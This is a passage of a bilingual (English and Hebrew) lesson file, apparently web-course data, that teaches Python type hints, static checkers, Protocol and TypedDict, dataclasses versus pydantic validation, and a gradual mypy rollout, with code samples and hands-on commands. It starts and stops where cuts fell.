<p>The interpreter returned <code>'33'</code> without a word. The comment below it shows where hints pay off: a <strong>static checker</strong> reads the code without running it, in your editor and in CI. It finds whole families of bugs before deploy: <code>None</code> where a value is required (the number one finding when you add types to a legacy codebase), arguments in the wrong order, misspelled attributes, a forgotten <code>await</code>, a missing case in a <code>match</code>.</p>
<p>The two established checkers are mypy and pyright. The row about unannotated functions is the one that surprises people:</p>
<table>
<tr><th></th><th>mypy</th><th>pyright</th></tr>
<tr><td>Written in</td><td>Python (compiled with mypyc)</td><td>TypeScript (Node); powers Pylance in VS Code</td></tr>
<tr><td>Speed</td><td>Slower on big repos; incremental cache helps</td><td>Fast; good for editor feedback</td></tr>
<tr><td>Default on unannotated functions</td><td>Skips their bodies unless <code>--check-untyped-defs</code></td><td>Infers and checks them</td></tr>
<tr><td>Plugins</td><td>Yes (Django, pydantic, SQLAlchemy)</td><td>No plugins; relies on standard typing features</td></tr>
</table>
<p>So a clean mypy run on old code may only mean that mypy skipped it. Two newer checkers written in Rust, Astral's <code>ty</code> and Meta's <code>pyrefly</code>, appeared in 2025 and are much faster. Both have stable releases now, but compare their findings with your current checker on your own code before one of them becomes the CI gate.</p>
<p>The syntax also became lighter over the years. This is what you'll see in modern code:</p>
<ul>
<li>3.9+: <code>list[int]</code> and <code>dict[str, int]</code>.</li>
<li>3.10+: <code>X | None</code> instead of <code>Optional[X]</code>.</li>
<li>3.11+: <code>Self</code>.</li>
<li>3.12+ (PEP 695): generics such as <code>def first[T](xs: list[T]) -&gt; T</code>, and <code>type Json = dict[str, "Json"] | list["Json"] | str | int | float | bool | None</code>.</li>
<li>3.14+ (PEP 649/749): annotations are evaluated lazily, so forward references no longer need quotes.</li>
</ul>
<blockquote>⚠️ Production tip: <code>Optional[int]</code> means "int or None", not "optional argument". A parameter is optional only if it has a default.</blockquote>
<p>An <code>int</code> is easy to annotate. How do you annotate "anything that can store a file"?</p>`,
        he: `<p>Python שומר annotations כ-metadata, ב-<code>f.__annotations__</code>, ומעבר לזה <strong>מתעלם מהן בזמן ריצה</strong>. הנה הבאג מהפתיחה בשתי שורות. השווה בין מה שה-interpreter עושה לבין מה ש-mypy אומר:</p>
<pre>def scale(replicas: int) -&gt; int:
    return replicas * 2

scale("3")        # returns '33': no error at runtime
                  # mypy: error: Argument 1 to "scale" has incompatible type "str"; expected "int"  [arg-type]</pre>
<p>ה-interpreter החזיר <code>'33'</code> בלי להגיד מילה. ההערה שמתחת מראה איפה ה-hints משתלמים: <strong>static checker</strong> קורא את הקוד בלי להריץ אותו, בעורך וב-CI. הוא מוצא משפחות שלמות של באגים לפני ה-deploy: <code>None</code> במקום שבו חייב להיות ערך (הממצא מספר אחת כשמוסיפים טיפוסים לקוד legacy), ארגומנטים בסדר לא נכון, שמות שדות עם שגיאת כתיב, <code>await</code> שנשכח, ומקרה חסר ב-<code>match</code>.</p>
<p>שני ה-checkers הוותיקים הם mypy ו-pyright. השורה על פונקציות בלי annotations היא זו שמפתיעה אנשים:</p>
<table>
<tr><th></th><th>mypy</th><th>pyright</th></tr>
<tr><td>כתוב ב-</td><td>Python (מקומפל עם mypyc)</td><td>TypeScript (Node); מניע את Pylance ב-VS Code</td></tr>
<tr><td>מהירות</td><td>איטי יותר בריפו גדול; ה-cache האינקרמנטלי עוזר</td><td>מהיר; טוב לפידבק בעורך</td></tr>
<tr><td>פונקציות בלי annotations</td><td>מדלג על הגוף שלהן, אלא אם יש <code>--check-untyped-defs</code></td><td>מסיק טיפוסים ובודק אותן</td></tr>
<tr><td>Plugins</td><td>כן (Django, pydantic, SQLAlchemy)</td><td>אין plugins; נשען על יכולות typing סטנדרטיות</td></tr>
</table>
<p>כלומר, ריצה נקייה של mypy על קוד ישן אולי אומרת רק ש-mypy דילג עליו. שני checkers חדשים יותר שכתובים ב-Rust, <code>ty</code> של Astral ו-<code>pyrefly</code> של Meta, הופיעו ב-2025 והם הרבה יותר מהירים. לשניהם כבר יש גרסאות יציבות, אבל לפני שאחד מהם הופך לשער ב-CI, השווה את הממצאים שלו ל-checker הנוכחי על הקוד שלך.</p>
<p>גם התחביר נעשה קל יותר עם השנים. זה מה שתראה בקוד מודרני:</p>
<ul>
<li>מגרסה 3.9: <code>list[int]</code> וגם <code>dict[str, int]</code>.</li>
<li>מגרסה 3.10: <code>X | None</code> במקום <code>Optional[X]</code>.</li>
<li>מגרסה 3.11: <code>Self</code>.</li>
<li>מגרסה 3.12 (PEP 695): generics כמו <code>def first[T](xs: list[T]) -&gt; T</code>, וגם <code>type Json = dict[str, "Json"] | list["Json"] | str | int | float | bool | None</code>.</li>
<li>מגרסה 3.14 (PEP 649 ו-PEP 749): ה-annotations מחושבות בעצלות, ולכן forward references כבר לא צריכים מרכאות.</li>
</ul>
<blockquote>⚠️ טיפ לפרודקשן: <code>Optional[int]</code> פירושו "int או None", לא "ארגומנט אופציונלי". פרמטר הוא אופציונלי רק אם יש לו ערך ברירת מחדל.</blockquote>
<p>ל-<code>int</code> קל לכתוב annotation. איך כותבים "כל דבר שיודע לשמור קובץ"?</p>`
      }
    },
    {
      h: { en: "Describing shapes: Protocol, TypedDict and Literal", he: "לתאר צורות: Protocol, TypedDict ו-Literal" },
      body: {
        en: `<p>There are two ways to say it. With an <strong>ABC</strong> (abstract base class), a class counts only if it <em>inherits</em> from the base. That's called nominal typing. With a <strong>Protocol</strong> (PEP 544), anything that has the matching methods counts, with no inheritance. That's structural typing: duck typing that a checker can verify.</p>
<p>The next sample shows a Protocol first, and then two more tools for describing shapes. Notice that neither <code>S3Store</code> nor <code>FakeStore</code> mentions <code>BlobStore</code>:</p>
<pre>from typing import Protocol, Literal, TypedDict, NotRequired, assert_never

class BlobStore(Protocol):
    def put(self, key: str, data: bytes) -&gt; None: ...
    def get(self, key: str) -&gt; bytes: ...

class S3Store:                       # no inheritance from BlobStore
    def put(self, key: str, data: bytes) -&gt; None: ...
    def get(self, key: str) -&gt; bytes: ...

class FakeStore:                     # for tests: a dict, still a BlobStore
    def __init__(self) -&gt; None: self.d: dict[str, bytes] = {}
    def put(self, key: str, data: bytes) -&gt; None: self.d[key] = data
    def get(self, key: str) -&gt; bytes: return self.d[key]

def backup(store: BlobStore, path: str) -&gt; None: ...
backup(S3Store(), "/data")            # OK
backup(FakeStore(), "/data")          # OK

Env = Literal["dev", "staging", "prod"]

class DeployEvent(TypedDict):          # typed shape for an existing dict/JSON
    service: str
    env: Env
    replicas: int
    canary: NotRequired[bool]

def approvals_needed(env: Env) -&gt; int:
    match env:
        case "dev": return 0
        case "staging": return 1
        case "prod": return 2
        case _: assert_never(env)      # add "dr" to Env and the checker flags this line</pre>
<p><code>backup</code> accepts both stores because their methods match. This is ideal for classes you don't own, such as a vendor's client, and for fakes in tests. Choose an <strong>ABC</strong> when you want shared code in the base, or a hard check at runtime (<code>TypeError: Can't instantiate abstract class</code>). You can add <code>@runtime_checkable</code> to a Protocol so that <code>isinstance(x, BlobStore)</code> works, but it only checks that the method names exist, not their signatures.</p>
<p><code>Literal</code> limits a value to a fixed list. Together with <code>assert_never</code> it makes the checker your reminder: on the day somebody adds <code>"dr"</code> to <code>Env</code>, every <code>match</code> that forgot it is flagged.</p>
<p><strong>TypedDict</strong> gives a shape to a dict. At runtime it's still a plain <code>dict</code>, with no cost and no validation, so it's good for JSON that you already trust. The JSON that asked for <code>"3"</code> replicas wasn't in that group.</p>`,
        he: `<p>יש שתי דרכים להגיד את זה. עם <strong>ABC</strong> (abstract base class), מחלקה נחשבת רק אם היא <em>יורשת</em> מהבסיס. לזה קוראים nominal typing. עם <strong>Protocol</strong> (PEP 544), כל מה שיש לו מתודות מתאימות נחשב, בלי ירושה. זה structural typing: duck typing ש-checker יכול לבדוק.</p>
<p>הדוגמה הבאה מראה קודם Protocol, ואחריו עוד שני כלים לתיאור צורות. שים לב שגם <code>S3Store</code> וגם <code>FakeStore</code> לא מזכירות את <code>BlobStore</code>:</p>
<pre>from typing import Protocol, Literal, TypedDict, NotRequired, assert_never

class BlobStore(Protocol):
    def put(self, key: str, data: bytes) -&gt; None: ...
    def get(self, key: str) -&gt; bytes: ...

class S3Store:                       # no inheritance from BlobStore
    def put(self, key: str, data: bytes) -&gt; None: ...
    def get(self, key: str) -&gt; bytes: ...

class FakeStore:                     # for tests: a dict, still a BlobStore
    def __init__(self) -&gt; None: self.d: dict[str, bytes] = {}
    def put(self, key: str, data: bytes) -&gt; None: self.d[key] = data
    def get(self, key: str) -&gt; bytes: return self.d[key]

def backup(store: BlobStore, path: str) -&gt; None: ...
backup(S3Store(), "/data")            # OK
backup(FakeStore(), "/data")          # OK

Env = Literal["dev", "staging", "prod"]

class DeployEvent(TypedDict):          # typed shape for an existing dict/JSON
    service: str
    env: Env
    replicas: int
    canary: NotRequired[bool]

def approvals_needed(env: Env) -&gt; int:
    match env:
        case "dev": return 0
        case "staging": return 1
        case "prod": return 2
        case _: assert_never(env)      # add "dr" to Env and the checker flags this line</pre>
<p>הפונקציה <code>backup</code> מקבלת את שני ה-stores כי המתודות שלהם מתאימות. זה אידיאלי למחלקות שלא שייכות לך, כמו client של ספק, ול-fakes בבדיקות. בחר ב-<strong>ABC</strong> כשאתה רוצה קוד משותף בבסיס, או בדיקה קשיחה בזמן ריצה (<code>TypeError: Can't instantiate abstract class</code>). אפשר להוסיף ל-Protocol את <code>@runtime_checkable</code> כדי ש-<code>isinstance(x, BlobStore)</code> יעבוד, אבל הוא בודק רק שהשמות של המתודות קיימים, לא את החתימות.</p>
<p><code>Literal</code> מגביל ערך לרשימה קבועה. יחד עם <code>assert_never</code> הוא הופך את ה-checker לתזכורת: ביום שמישהו יוסיף <code>"dr"</code> ל-<code>Env</code>, כל <code>match</code> ששכח את המקרה הזה יסומן.</p>
<p><strong>TypedDict</strong> נותן צורה ל-dict. בזמן ריצה הוא עדיין <code>dict</code> רגיל, בלי עלות ובלי validation, ולכן הוא טוב ל-JSON שאתה כבר סומך עליו. ה-JSON שביקש <code>"3"</code> replicas לא היה בקבוצה הזאת.</p>`
      }
    },
    {
      h: { en: "Dataclasses for the inside, pydantic for the door", he: "Dataclasses לבפנים, pydantic לכניסה" },
      body: {
        en: `<p>Everything so far describes data. Now we need to store it, and to check it. A <strong>dataclass</strong> does the first job: it writes the constructor, the comparison and the repr for you. Look at the port in this one:</p>
<pre>from dataclasses import dataclass, field

@dataclass(frozen=True, slots=True, kw_only=True)    # slots/kw_only: 3.10+
class Target:
    host: str
    port: int = 443
    tags: tuple[str, ...] = ()                        # immutable default
    labels: dict[str, str] = field(default_factory=dict)

t = Target(host="api.internal", port="8443")          # no error! dataclasses don't validate
t.port = 1                                            # FrozenInstanceError</pre>
<p>The port is the string <code>"8443"</code>, although the field says <code>int</code>, and nothing complained. A dataclass trusts its caller. <strong>Pydantic</strong> doesn't: it checks each value when the object is created. <strong>attrs</strong> sits between them. The table helps you choose:</p>
<table>
<tr><th></th><th>dataclasses (stdlib)</th><th>attrs</th><th>pydantic v2</th></tr>
<tr><td>Purpose</td><td>Boilerplate-free records</td><td>Same, more features, older and faster-moving</td><td>Parse and validate untrusted data</td></tr>
<tr><td>Runtime validation</td><td>None</td><td>Opt-in validators</td><td>Always; coerces <code>"8443"</code> to <code>8443</code> in lax mode</td></tr>
<tr><td>Speed to construct</td><td>Fast</td><td>Fast</td><td>Slower per object (core in Rust, still does real work)</td></tr>
<tr><td>JSON in/out, JSON Schema</td><td>No</td><td>Via cattrs</td><td>Built in: <code>model_validate_json</code>, <code>model_dump_json</code>, <code>model_json_schema</code></td></tr>
<tr><td>Use for</td><td>Internal domain objects, value objects</td><td>Same, when you need converters/validators without pydantic</td><td>API bodies, config, messages from queues, LLM tool output</td></tr>
</table>
<p>In short, dataclasses are for data you created, and pydantic is for data somebody sent you. This is the model our scaling API needed. Follow the constraints, and then the error at the end:</p>
<pre>from pydantic import BaseModel, ConfigDict, Field, field_validator

class ScaleRequest(BaseModel):
    model_config = ConfigDict(extra="forbid", frozen=True)   # unknown fields = error
    service: str = Field(pattern=r"^[a-z][a-z0-9-]{1,40}$")
    replicas: int = Field(ge=0, le=200)
    env: Literal["dev", "staging", "prod"]

    @field_validator("service")
    @classmethod
    def not_reserved(cls, v: str) -&gt; str:
        if v in {"kube-system", "default"}:
            raise ValueError("reserved name")
        return v

req = ScaleRequest.model_validate_json(raw_body)   # bytes in, typed object out
# pydantic_core._pydantic_core.ValidationError: 1 validation error for ScaleRequest
# replicas
#   Input should be less than or equal to 200 [type=less_than_equal, input_value=5000, input_type=int]</pre>
<p>A request for 5,000 replicas is now refused with the name of the field, the rule and the value. <code>extra="forbid"</code> also catches a misspelled field instead of ignoring it. And <code>"3"</code> would arrive as the number 3, because in its default lax mode pydantic converts a clean numeric string.</p>
<p>If you find pydantic v1 code, these are the renames: <code>parse_obj</code> → <code>model_validate</code>, <code>.dict()</code> → <code>model_dump()</code>, <code>@validator</code> → <code>@field_validator</code>, <code>class Config</code> → <code>model_config</code>. <code>BaseSettings</code> moved to a separate package, <code>pydantic-settings</code>, which <a href="#/lesson/python-infra-toolbox">the Python infra toolbox lesson</a> uses to read config from environment variables. To validate a type that isn't a model, use <code>TypeAdapter(list[Target])</code>.</p>
<p>You have a model that refuses bad data. Where in the program should it stand?</p>`,
        he: `<p>עד עכשיו רק תיארנו מידע. עכשיו צריך להחזיק אותו, וגם לבדוק אותו. את העבודה הראשונה עושה <strong>dataclass</strong>: הוא כותב בשבילך את ה-constructor, את ההשוואה ואת ה-repr. הסתכל על ה-port כאן:</p>
<pre>from dataclasses import dataclass, field

@dataclass(frozen=True, slots=True, kw_only=True)    # slots/kw_only: 3.10+
class Target:
    host: str
    port: int = 443
    tags: tuple[str, ...] = ()                        # immutable default
    labels: dict[str, str] = field(default_factory=dict)

t = Target(host="api.internal", port="8443")          # no error! dataclasses don't validate
t.port = 1                                            # FrozenInstanceError</pre>
<p>ה-port הוא המחרוזת <code>"8443"</code>, למרות שבשדה כתוב <code>int</code>, ואף אחד לא התלונן. dataclass סומך על מי שקורא לו. <strong>Pydantic</strong> לא סומך: הוא בודק כל ערך כשהאובייקט נוצר. <strong>attrs</strong> נמצא ביניהם. הטבלה עוזרת לבחור:</p>
<table>
<tr><th></th><th>dataclasses (stdlib)</th><th>attrs</th><th>pydantic v2</th></tr>
<tr><td>מטרה</td><td>רשומות בלי boilerplate</td><td>אותו דבר, עם יותר יכולות, ותיק יותר ומתפתח מהר יותר</td><td>פענוח ו-validation של מידע לא אמין</td></tr>
<tr><td>Validation בזמן ריצה</td><td>אין</td><td>validators לפי בחירה</td><td>תמיד; במצב lax ממיר <code>"8443"</code> ל-<code>8443</code></td></tr>
<tr><td>מהירות יצירה</td><td>מהיר</td><td>מהיר</td><td>איטי יותר לכל אובייקט (הליבה ב-Rust, אבל היא עושה עבודה אמיתית)</td></tr>
<tr><td>JSON פנימה והחוצה, JSON Schema</td><td>לא</td><td>דרך cattrs</td><td>מובנה: <code>model_validate_json</code>, <code>model_dump_json</code>, <code>model_json_schema</code></td></tr>
<tr><td>מתי</td><td>אובייקטי domain פנימיים, value objects</td><td>אותו דבר, כשצריך converters ו-validators בלי pydantic</td><td>גופי API, config, הודעות מתורים, פלט של tools ב-LLM</td></tr>
</table>
<p>בקיצור, dataclasses הם למידע שאתה יצרת, ו-pydantic הוא למידע שמישהו שלח לך. זה ה-model שה-API של ה-scaling היה צריך. עקוב אחרי האילוצים, ואז אחרי השגיאה שבסוף:</p>
<pre>from pydantic import BaseModel, ConfigDict, Field, field_validator

class ScaleRequest(BaseModel):
    model_config = ConfigDict(extra="forbid", frozen=True)   # unknown fields = error
    service: str = Field(pattern=r"^[a-z][a-z0-9-]{1,40}$")
    replicas: int = Field(ge=0, le=200)
    env: Literal["dev", "staging", "prod"]

    @field_validator("service")
    @classmethod
    def not_reserved(cls, v: str) -&gt; str:
        if v in {"kube-system", "default"}:
            raise ValueError("reserved name")
        return v

req = ScaleRequest.model_validate_json(raw_body)   # bytes in, typed object out
# pydantic_core._pydantic_core.ValidationError: 1 validation error for ScaleRequest
# replicas
#   Input should be less than or equal to 200 [type=less_than_equal, input_value=5000, input_type=int]</pre>
<p>בקשה ל-5,000 replicas נדחית עכשיו עם שם השדה, הכלל והערך. ההגדרה <code>extra="forbid"</code> גם תופסת שדה עם שגיאת כתיב במקום להתעלם ממנו. ו-<code>"3"</code> היה מגיע בתור המספר 3, כי במצב ברירת המחדל שלו, lax, הספרייה ממירה מחרוזת שהיא מספר תקין.</p>
<p>אם אתה פוגש קוד של pydantic v1, אלה שינויי השמות: <code>parse_obj</code> הפך ל-<code>model_validate</code>, <code>.dict()</code> ל-<code>model_dump()</code>, <code>@validator</code> ל-<code>@field_validator</code>, ו-<code>class Config</code> ל-<code>model_config</code>. ה-<code>BaseSettings</code> עבר לחבילה נפרדת, <code>pydantic-settings</code>, וב<a href="#/lesson/python-infra-toolbox">שיעור על ארגז הכלים של Python לתשתיות</a> קוראים איתה config ממשתני סביבה. כדי לבדוק טיפוס שהוא לא model, משתמשים ב-<code>TypeAdapter(list[Target])</code>.</p>
<p>יש לך model שדוחה מידע לא תקין. איפה בתוכנית הוא צריך לעמוד?</p>`
      }
    },
    {
      h: { en: "Parse once, at the edge", he: "לפענח פעם אחת, בקצה" },
      body: {
        en: `<p>At the edge, and only there. The idea comes from <a href="#/lesson/pr-input-validation">the input validation lesson</a> and is called "parse, don't validate": turn raw input, once, into a type that <em>cannot represent an invalid state</em>. Follow the type of the data as it moves down this drawing:</p>
<pre>  HTTP body / env / YAML / SQS message   (untrusted: dict[str, Any], str, bytes)
           │
           ▼   ScaleRequest.model_validate_json(...)   &lt;- the ONE place errors become 400s
  ScaleRequest (frozen, typed)
           │
           ▼   plan = build_plan(req)      # pure, typed, no isinstance checks
  Plan (dataclass) ──▶ apply(plan, k8s: K8sClient)   # K8sClient is a Protocol, faked in tests</pre>
<p>Above the first arrow the data can be anything. Below it there is only <code>ScaleRequest</code>, so no function inside has to check again. The two tools now work together: pydantic guarantees the value at runtime, and the type checker proves that nobody passes a raw <code>dict</code> inside.</p>
<p>A few decisions come up when you apply this:</p>
<ul>
<li><strong>Don't use pydantic models everywhere inside.</strong> Validation on each construction costs CPU, and it ties your core to the wire format. If a hot path builds millions of objects, convert to dataclasses after the edge.</li>
<li><strong>Give ids their own types.</strong> <code>UserId = NewType("UserId", int)</code> stops you from passing an <code>OrderId</code> where a <code>UserId</code> is expected, at no runtime cost.</li>
<li><strong>Choose strict or lax.</strong> With <code>ConfigDict(strict=True)</code> there is no conversion, and <code>"5"</code> is an error. That fits contracts between your own services. Lax mode is friendlier for config files and query strings, where everything is text.</li>
<li><strong>Require a timezone.</strong> Use <code>AwareDatetime</code> at the boundary. The reasons are in <a href="#/lesson/pr-time-timestamps">time and timestamps</a>.</li>
</ul>
<p>In a new service you can start this way. Most of us get a repo with 300,000 lines and no types at all.</p>`,
        he: `<p>בקצה, ורק שם. הרעיון מגיע מ<a href="#/lesson/pr-input-validation">השיעור על input validation</a> ונקרא "parse, don't validate": הופכים קלט גולמי, פעם אחת, לטיפוס <em>שלא יכול לייצג מצב לא חוקי</em>. עקוב אחרי הטיפוס של המידע כשהוא יורד בציור:</p>
<pre>  HTTP body / env / YAML / SQS message   (untrusted: dict[str, Any], str, bytes)
           │
           ▼   ScaleRequest.model_validate_json(...)   &lt;- the ONE place errors become 400s
  ScaleRequest (frozen, typed)
           │
           ▼   plan = build_plan(req)      # pure, typed, no isinstance checks
  Plan (dataclass) ──▶ apply(plan, k8s: K8sClient)   # K8sClient is a Protocol, faked in tests</pre>
<p>מעל החץ הראשון המידע יכול להיות כל דבר. מתחתיו יש רק <code>ScaleRequest</code>, ולכן אף פונקציה בפנים לא צריכה לבדוק שוב. שני הכלים עובדים עכשיו יחד: pydantic מבטיח את הערך בזמן ריצה, וה-type checker מוכיח שאף אחד לא מעביר פנימה <code>dict</code> גולמי.</p>
<p>כמה החלטות עולות כשמיישמים את זה:</p>
<ul>
<li><strong>אל תשתמש ב-models של pydantic בכל מקום בפנים.</strong> validation בכל יצירה עולה CPU, וקושר את הליבה שלך לפורמט של התקשורת. אם hot path בונה מיליוני אובייקטים, המר ל-dataclasses אחרי הקצה.</li>
<li><strong>תן ל-ids טיפוסים משלהם.</strong> <code>UserId = NewType("UserId", int)</code> מונע ממך להעביר <code>OrderId</code> במקום שמצפה ל-<code>UserId</code>, בלי עלות בזמן ריצה.</li>
<li><strong>בחר בין strict ל-lax.</strong> עם <code>ConfigDict(strict=True)</code> אין המרות, ו-<code>"5"</code> הוא שגיאה. זה מתאים לחוזים בין שירותים שלך. מצב lax ידידותי יותר לקבצי config ול-query strings, שבהם הכל טקסט.</li>
<li><strong>דרוש timezone.</strong> השתמש ב-<code>AwareDatetime</code> בגבול. ההסבר נמצא בשיעור על <a href="#/lesson/pr-time-timestamps">זמן ו-timestamps</a>.</li>
</ul>
<p>בשירות חדש אפשר להתחיל ככה. רובנו מקבלים repo של 300,000 שורות בלי טיפוסים בכלל.</p>`
      }
    },
    {
      h: { en: "Adding types to a legacy codebase, one module at a time", he: "להוסיף טיפוסים לקוד legacy, מודול אחרי מודול" },
      body: {
        en: `<p>You can't turn on <code>--strict</code> for 300k lines and expect a green build. Use a <strong>ratchet</strong> instead: every new or touched module is strict, the rest is tolerated, and the bar only moves up. In mypy this is a config file with one global section and a few overrides:</p>
<pre># pyproject.toml
[tool.mypy]
python_version = "3.12"
warn_unused_ignores = true          # stale ignores become errors
warn_redundant_casts = true
check_untyped_defs = true
disallow_untyped_defs = false       # global: lenient

[[tool.mypy.overrides]]
module = ["billing.*", "deploy.planner"]
disallow_untyped_defs = true        # new code: strict, flag by flag
disallow_any_generics = true
warn_return_any = true

[[tool.mypy.overrides]]
module = ["legacy.reports.*"]
ignore_errors = true                # quarantined, shrinks over time

[[tool.mypy.overrides]]
module = ["some_untyped_vendor_lib.*"]
ignore_missing_imports = true</pre>
<p>The first override lists the strict flags one by one, and that's on purpose. Writing <code>strict = true</code> inside an override looks shorter, but mypy then turns strict on for the whole run, legacy code included. The second override is the quarantine: errors there are hidden, and the list should get shorter with time.</p>
<p>A plan that works in practice:</p>
<ol>
<li>Start with <code>check_untyped_defs</code> and fix the real bugs it finds, mostly missing <code>None</code> handling.</li>
<li>Add stubs, which are type files for libraries that have none: <code>types-requests</code>, <code>types-PyYAML</code>, <code>boto3-stubs[s3,ec2]</code>.</li>
<li>Type the boundaries first: the public functions of each package and the API handlers. Inference fills in a lot of the inside.</li>
<li>When you must silence an error, name it: <code># type: ignore[union-attr]</code>, and never a bare <code># type: ignore</code>.</li>
<li>Run the checker in CI on every PR (<code>uv run mypy .</code> or <code>pyright</code>), with <code>ruff</code> for lint. Track the number of ignores and of <code>Any</code> as a metric (<code>mypy --html-report</code> or <code>--any-exprs-report</code>).</li>
</ol>
<blockquote>💡 Real world: a team typing a 120k-line deploy tool found 31 real bugs in the first two weeks, 22 of them <code>Optional</code> values used without a check, three of which matched past incidents ("AttributeError: 'NoneType' object has no attribute 'spec'" when a Deployment was missing).</blockquote>
<p>And the 33 replicas? Two things were missing. The handler needed a pydantic model, so that <code>"3"</code> would become 3 or be refused. And the code behind it needed a checker, so that nobody could pass raw JSON into <code>scale</code>. Remember it as hints for the tools, pydantic for the door. To run mypy and pydantic with the same versions on every machine, continue to <a href="#/lesson/py-packaging-envs">packaging and environments</a>.</p>`,
        he: `<p>אי אפשר להדליק <code>--strict</code> על 300k שורות ולצפות ל-build ירוק. במקום זה משתמשים ב-<strong>ratchet</strong>: כל מודול חדש או שנגעו בו הוא strict, את השאר סובלים, והרף רק עולה. ב-mypy זה קובץ config עם חלק גלובלי אחד וכמה overrides:</p>
<pre># pyproject.toml
[tool.mypy]
python_version = "3.12"
warn_unused_ignores = true          # stale ignores become errors
warn_redundant_casts = true
check_untyped_defs = true
disallow_untyped_defs = false       # global: lenient

[[tool.mypy.overrides]]
module = ["billing.*", "deploy.planner"]
disallow_untyped_defs = true        # new code: strict, flag by flag
disallow_any_generics = true
warn_return_any = true

[[tool.mypy.overrides]]
module = ["legacy.reports.*"]
ignore_errors = true                # quarantined, shrinks over time

[[tool.mypy.overrides]]
module = ["some_untyped_vendor_lib.*"]
ignore_missing_imports = true</pre>
<p>ה-override הראשון מפרט את הדגלים של strict אחד אחד, וזה בכוונה. הכתיבה <code>strict = true</code> בתוך override נראית קצרה יותר, אבל אז mypy מדליק strict על כל הריצה, כולל קוד ה-legacy. ה-override השני הוא ההסגר: השגיאות שם מוסתרות, והרשימה אמורה להתקצר עם הזמן.</p>
<p>תוכנית שעובדת בפועל:</p>
<ol>
<li>מתחילים עם <code>check_untyped_defs</code> ומתקנים את הבאגים האמיתיים שהוא מוצא, בעיקר טיפול חסר ב-<code>None</code>.</li>
<li>מוסיפים stubs, קבצי טיפוסים לספריות שאין להן: <code>types-requests</code>, <code>types-PyYAML</code>, <code>boto3-stubs[s3,ec2]</code>.</li>
<li>נותנים טיפוסים קודם לגבולות: לפונקציות הציבוריות של כל package ול-handlers של ה-API. ה-inference משלים הרבה מהפנים.</li>
<li>כשחייבים להשתיק שגיאה, קוראים לה בשם: <code># type: ignore[union-attr]</code>, ואף פעם לא <code># type: ignore</code> חשוף.</li>
<li>מריצים את ה-checker ב-CI על כל PR (<code>uv run mypy .</code> או <code>pyright</code>), עם <code>ruff</code> ל-lint. עוקבים אחרי מספר ה-ignores וה-<code>Any</code> כמדד (<code>mypy --html-report</code> או <code>--any-exprs-report</code>).</li>
</ol>
<blockquote>💡 מהשטח: צוות שהוסיף טיפוסים לכלי deploy של 120k שורות מצא 31 באגים אמיתיים בשבועיים הראשונים, 22 מהם ערכי <code>Optional</code> שהשתמשו בהם בלי בדיקה, ושלושה מהם תאמו לתקלות עבר ("AttributeError: 'NoneType' object has no attribute 'spec'" כש-Deployment היה חסר).</blockquote>
<p>ומה עם 33 ה-replicas? שני דברים היו חסרים. ה-handler היה צריך model של pydantic, כדי ש-<code>"3"</code> יהפוך ל-3 או יידחה. והקוד שמאחוריו היה צריך checker, כדי שאף אחד לא יוכל להעביר JSON גולמי ל-<code>scale</code>. זכור את זה כך: hints בשביל הכלים, pydantic בשביל הדלת. כדי להריץ את mypy ואת pydantic באותן גרסאות על כל מכונה, המשך לשיעור על <a href="#/lesson/py-packaging-envs">אריזה וסביבות</a>.</p>`
      }
    }
  ],
  handsOn: [
    { cmd: `python -c "def f(n: int) -> int: return n * 2
print(f('3'), f.__annotations__)"`, what: { en: "Hints are not enforced at runtime: f('3') returns '33'.", he: "ה-hints לא נאכפים בזמן ריצה: f('3') מחזיר '33'." } },
    { cmd: `uvx mypy --strict app/`, what: { en: "Run mypy in strict mode without installing it into your project (uvx runs a tool in a throwaway env).", he: "הרץ mypy במצב strict בלי להתקין אותו בפרויקט (uvx מריץ כלי בסביבה זמנית)." } },
    { cmd: `uvx pyright app/`, what: { en: "Compare pyright's findings and speed with mypy on the same code.", he: "השווה את הממצאים והמהירות של pyright מול mypy על אותו קוד." } },
    { cmd: `uv run --with pydantic python -c "from pydantic import BaseModel
class R(BaseModel): replicas: int
print(R.model_validate({'replicas': '3'})); R.model_validate({'replicas': 'three'})"`, what: { en: "See lax coercion ('3' becomes 3) and a real ValidationError message.", he: "תראה המרה במצב lax ('3' הופך ל-3) והודעת ValidationError אמיתית." } }
  ],
  mnemonic: {
    en: "Hints for tools, pydantic for the door, dataclasses for the house, Protocol for 'quacks like'.",
    he: "Hints בשביל הכלים, pydantic בשביל הדלת, dataclasses בשביל הבית, ו-Protocol בשביל 'מגעגע כמו ברווז'."
  },
  pitfalls: [
    { en: "Believing type hints validate input. A request body annotated as ScaleRequest in plain code is still whatever json.loads produced; only a parser (pydantic, msgspec, attrs validators) checks it at runtime.", he: "להאמין ש-type hints בודקים קלט. גוף בקשה עם annotation של ScaleRequest בקוד רגיל הוא עדיין מה ש-json.loads החזיר; רק parser (pydantic, msgspec, validators של attrs) בודק אותו בזמן ריצה." },
    { en: "Sprinkling bare '# type: ignore' and Any until CI is green. You keep the cost of annotations and lose the safety. Use specific error codes and warn_unused_ignores.", he: "לפזר '# type: ignore' חשוף ו-Any עד שה-CI ירוק. נשארת עם העלות של ה-annotations ומאבד את הבטיחות. השתמש בקודי שגיאה ספציפיים וב-warn_unused_ignores." },
    { en: "Using pydantic models for every internal object in a hot loop. Validation on each construction can dominate CPU; validate at the edge, then use dataclasses or plain tuples inside.", he: "שימוש ב-models של pydantic לכל אובייקט פנימי בלולאה חמה. validation בכל יצירה יכול להשתלט על ה-CPU; בודקים בקצה, ובפנים משתמשים ב-dataclasses או ב-tuples פשוטים." },
    { en: "Mutable defaults in dataclasses: 'tags: list[str] = []' raises ValueError at class definition; use field(default_factory=list).", he: "ערכי ברירת מחדל mutable ב-dataclasses: 'tags: list[str] = []' זורק ValueError בהגדרת המחלקה; השתמש ב-field(default_factory=list)." }
  ],
  interview: [
    {
      q: { en: "Type hints are ignored at runtime. So why bother, and how do you actually protect a service from bad input?", he: "Type hints לא נבדקים בזמן ריצה. אז למה לטרוח, ואיך באמת מגנים על שירות מקלט רע?" },
